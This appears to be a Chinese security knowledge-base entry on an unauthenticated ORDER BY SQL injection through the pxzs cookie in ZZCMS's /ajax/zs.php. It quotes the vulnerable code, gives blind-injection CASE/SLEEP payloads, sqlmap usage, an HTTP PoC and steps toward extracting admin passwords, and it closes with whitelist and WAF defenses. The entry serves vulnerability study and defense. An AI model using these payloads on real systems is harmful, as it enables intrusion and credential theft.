---
id: web-generic-sqli-zzcms-ajax-zs-cookie-pxzs-orderby
title: ZZCMS ajax/zs.php cookie pxzs 直接拼入 ORDER BY：无引号注入，sqlmap 布尔/时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: zzcms-ajax-zs-cookie-pxzs-orderby-sqli
tags:
- sqli
- php
- zzcms
- cookie
- order-by
- blind
- audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: verifier-V1266
  verified_at: '2026-12-14T18:46:47+08:00'
  notes: '已对照原文与图17-19核对：ajax/zs.php 第10行 pxzs 取 Cookie、第45行 order by groupid desc,elite desc,$px desc limit；sqlmap 识别 Cookie #1* 布尔/时间盲注，payload sendtime desc # 与 CASE 子查询与截图一致。原文未明确受影响版本，未设 affected_versions。未验证点：未复现。'
url: /docs/web/generic/sqli/web-generic-sqli-zzcms-ajax-zs-cookie-pxzs-orderby/
draft: false
kb_aliases:
- pxzs 注入
- ORDER BY cookie 注入
- ajax/zs.php 注入
- zzcms 排序注入
- 无引号 cookie 注入
---

## 一句话结论

ZZCMS 前台 `/ajax/zs.php` 从 Cookie 取 `pxzs`（默认 `sendtime`）后原样拼进 `ORDER BY` 子句（`order by groupid desc,elite desc,$px desc`），拼接点无引号、Cookie 又不经任何过滤，攻击者可用 `sendtime desc * #` 或 CASE/子查询构造布尔/时间盲注，原文用 sqlmap 以 `Cookie #1*` 注入点直接跑通。

## 原理

- **取值与拼接**：`ajax/zs.php` 第 10 行 `$px = isset($_COOKIE['pxzs']) ? $_COOKIE['pxzs'] : "sendtime";`，第 45 行 `$sql = $sql." order by groupid desc,elite desc,".$px." desc limit $last,$amount";`——Cookie 值进入 ORDER BY 的列位置，前后没有引号包裹。
- **为什么绕过全局过滤**：`inc/stopsqlin.php` 的 `zc_check` 虽然会 `addslashes(htmlspecialchars($_COOKIE))`，但注入点本身不需要引号：ORDER BY 后可以接表达式、`*`、子查询、CASE，注入不依赖字符串闭合。
- **ORDER BY 注入的约束**：不能直接 UNION 追加结果集，常用手法是：
  - 布尔盲注：`pxzs=(SELECT (CASE WHEN (条件) THEN 'sendtime desc ' ELSE (SELECT 2433 UNION SELECT 4617) END))`——条件真时排序正常、假时子查询返回多行触发报错；
  - 时间盲注：`pxzs=(CASE WHEN (条件) THEN SLEEP(5) ELSE 2742 END)`；
  - 报错注入：`extractvalue/updatexml` 塞进 ORDER BY 表达式。
- **sqlmap 验证**：原文 sqlmap 输出识别 `Cookie #1* (custom)` 注入点，给出 boolean-based blind 与 time-based blind 两种 payload，后端为 MySQL ≥5.0.12。
- **可达性**：`/ajax/zs.php` 为前台接口，无需登录，Cookie 直接可控。

## 触发条件

- 目标为 ZZCMS（原文称"某 CMS 2019 版本"，代码与 `zzcms_*` 表前缀对应 ZZCMS）。
- 能访问 `/ajax/zs.php` 且其排序参数来自 Cookie `pxzs`（未做列名白名单）。
- 数据库为 MySQL（CASE/SLEEP/子查询语法）。

## 利用步骤

1. 正常请求 `GET /ajax/zs.php`，确认接口可用。
2. 发送 `Cookie: pxzs=sendtime desc * #`，观察是否正常返回（`*` 被当作 ORDER BY 列表达式不报错），确认无引号拼接。
3. 用 sqlmap 指定 `--cookie="pxzs=*"` 或手工 CASE/SLEEP 载荷做布尔/时间盲注，逐步取库名、表名、管理员口令。
4. 排序注入不能 UNION 时，用 `(CASE WHEN ... THEN SLEEP(n) ELSE 1 END)` 按响应时间二分。

## PoC

```http
GET /ajax/zs.php HTTP/1.1
Host: target
Cookie: pxzs=sendtime desc * #
```

```text
# 时间盲注形态（sqlmap 识别到的 payload 风格）
Cookie: pxzs=(CASE WHEN (ascii(substr(database(),1,1))=122) THEN SLEEP(5) ELSE 2742 END)#
```

## 变体与关联

- 与库内 fastcms/filepress/craft 等 ORDER BY 注入卡同族：排序字段来自用户输入且无白名单；本卡的通道是 Cookie、拼接点在 `order by ...,$px desc` 的列位置。
- 同 CMS 的 Cookie 注入还有 `ajax/zs.php` 之外的多处（如 `zs/subzs.php` 的 `zzcmscpid` 拼进 `IN()`），说明该 CMS 对 Cookie 的信任面较大。
- 修复侧注意：ORDER BY 无法参数化，必须用列名白名单映射。

## 检测与防御

- 排序参数改为白名单映射（如 `sendtime=>"sendtime"`），不在 SQL 中拼接用户值。
- 全局过滤覆盖 Cookie 且对 ORDER BY 上下文做列名正则校验（`^[a-z_]+$`）。
- 数据库账户最小权限；WAF 对 ORDER BY 位置的子查询/CASE/SLEEP 做检测。
